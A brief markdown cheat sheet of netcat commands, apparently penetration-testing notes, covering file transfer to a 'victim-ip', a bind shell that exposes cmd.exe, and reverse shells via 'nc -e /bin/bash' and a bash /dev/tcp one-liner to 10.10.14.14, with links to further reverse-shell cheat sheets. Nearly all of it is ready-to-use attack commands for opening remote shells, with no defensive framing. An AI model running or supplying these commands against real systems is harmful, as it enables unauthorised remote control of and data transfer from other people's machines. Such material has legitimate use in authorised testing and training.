## Common commands
* Listen: `nc -nlvp 4444`
* Connect: `nc -nv victim-ip 4444`
* Listen to receive files: `nc -nlvp 4444 > wget.exe`
* Connect to send file: `nc -nv victim-ip 4444 < wget.exe`

## Bind shell
B connects to control A
* A: Listen: `nc -nlvp 4444 -e cmd.exe`
* B: Connect and control: `nc -nv A-ip 4444`

## Bind reverse shell
B connects to being controlled by A.
* A: Listen: `nc -nlvp 4444`
* B: Connect and being controlled: `nc -nv A-ip 4444 -e /bin/bash`
* B (bash): Connect and being controlled: `bash -i >& /dev/tcp/10.10.14.14/8888 0>&1`
* B (more language) http://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet and https://www.hackingtutorials.org/networking/hacking-netcat-part-2-bind-reverse-shells/
